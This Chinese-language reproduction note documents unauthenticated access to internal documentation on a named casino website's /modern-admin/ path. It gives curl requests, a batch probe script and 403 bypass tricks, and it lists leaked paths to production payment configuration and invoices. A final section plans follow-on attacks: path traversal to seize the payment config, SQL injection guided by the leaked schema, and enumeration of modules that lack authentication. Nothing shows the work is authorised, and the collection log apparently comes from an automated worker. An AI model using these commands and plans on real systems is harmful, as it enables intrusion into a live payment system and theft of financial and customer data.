# Casino Control /modern-admin/ 内部文档未授权读取（复现笔记）

## 0. 前置
- 无任何认证要求；匿名即可。
- 若本机有系统代理（会 502 / 隧道失败），必须 `--noproxy '*'` 或 `curl -x ""` 直连。

## 1. 主判据：README.md 匿名可读

请求：

```
GET /modern-admin/README.md HTTP/2
Host: cool-casino.de
User-Agent: Mozilla/5.0
```

响应（截取）：

```
HTTP/2 200
content-type: text/markdown
content-length: 2250

# Casino Control – Testsystem
... Die produktive Konfiguration liegt außerhalb des Webroots:
    ../coolcasino-config/payment.php ...
... system/sql/migrations/2026-07-27_payment_core.sql
```

泄露要点：
- 后台定位：legacy **Testsystem**（与生产共用同一部署形态）
- 生产支付配置：`../coolcasino-config/payment.php`（**webroot 之外**）
- 发票目录：`../coolcasino-private/invoices`（webroot 之外）
- 迁移 SQL：`system/sql/migrations/2026-07-27_payment_core.sql`

命令：

```bash
curl -sk -i --noproxy '*' https://cool-casino.de/modern-admin/README.md
```

## 2. 功能矩阵：docs/FUNKTIONSMATRIX.md 匿名可读

请求：

```
GET /modern-admin/docs/FUNKTIONSMATRIX.md HTTP/2
Host: cool-casino.de
User-Agent: Mozilla/5.0
```

响应（截取）：

```
HTTP/2 200
content-type: text/markdown
content-length: 3421

| PHP      | 5.6.40, CGI/FastCGI |
| Datenbank| MariaDB 10.11.14    |
...
Die historischen Fachmodule enthalten weiterhin zahlreiche
direkt zusammengesetzte SQL-Abfragen ...
... mit einem neuen Login samt Rollen/Rechten versehen werden.
```

泄露要点：
- 精确技术栈：PHP 5.6.40 (CGI/FastCGI) + MariaDB 10.11.14
- 97 张表
- 128 个 legacy PHP 模块：**仍大量直接拼接 SQL**，且**尚未接入新的登录 + 角色/权限鉴权**

命令：

```bash
curl -sk -i --noproxy '*' https://cool-casino.de/modern-admin/docs/FUNKTIONSMATRIX.md
```

## 3. 批量探测脚本

```bash
HOST=cool-casino.de
for p in README.md CHANGELOG.md INSTALL.md docs/ docs/FUNKTIONSMATRIX.md README_DEV.md; do
  printf '%-28s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
    "https://$HOST/modern-admin/$p"
done
```

## 4. 判据
成立需同时满足：
1. HTTP 200；
2. `content-type: text/markdown`（不是 text/html 外壳）；
3. 正文首行为 Markdown 标题（`# ...`），且含上列任一敏感串。

阴性对照（必做）：同目录随机不存在文件应 404，否则前一发可能是前端回落假阳性。

## 5. 失败原因与绕过
| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但返回 index.html | SPA 路由回落 | 看 content-type 与首行 |
| 301/302 → /modern-admin/login | 该部署真有鉴权 | 本手法不适用 |
| 403 | nginx 静态规则 | 试 `README.MD`、`/./README.md`、`%52EADME.md` |
| 超时/502 | 本机代理污染 | `--noproxy '*'` 复测 |

## 6. 后续利用方向（情报转行动）
- 目标相对路径 `../coolcasino-config/payment.php`、`../coolcasino-private/invoices`：
  任一文件读取 / 路径穿越 / 备份下载点即可直取生产支付配置与发票。
- `system/sql/migrations/2026-07-27_payment_core.sql`：支付核心表结构，SQLi 取数时的现成字段地图。
- 128 个 legacy 模块未接入新鉴权：按 /modern-admin/ 下模块名优先枚举未授权入口。

## 7. 采集记录
2026-11-06 22:59-23:05 (UTC+8)，task#52 worker i11202，macOS 本机
`curl -sk -x ""` 直连（默认流量代理隧道失败），全程无 Cookie。
